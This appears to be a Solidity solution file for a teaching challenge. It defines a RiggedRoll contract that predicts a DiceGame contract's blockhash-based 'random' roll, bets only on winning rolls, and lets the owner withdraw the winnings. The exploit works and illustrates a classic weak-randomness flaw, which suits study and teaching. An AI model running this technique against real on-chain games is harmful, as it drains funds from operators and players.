pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading

import "hardhat/console.sol";
//SPDX-License-Identifier: MIT

import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);

    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public diceGame;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    function riggedRoll() external {
        uint256 required = 0.002 ether;
        if (address(this).balance < required) revert NotEnoughETH(required, address(this).balance);

        // Reproduce exactly the "randomness" computed by DiceGame.rollTheDice()
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;

        // Only roll when we know we will win (roll <= 5)
        if (roll > 5) revert NotWinningRoll(roll);

        diceGame.rollTheDice{ value: required }();
    }

    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        if (_amount > address(this).balance) revert InsufficientBalance(_amount, address(this).balance);
        (bool sent, ) = payable(_addr).call{ value: _amount }("");
        require(sent, "Failed to send Ether");
    }

    receive() external payable {}
}
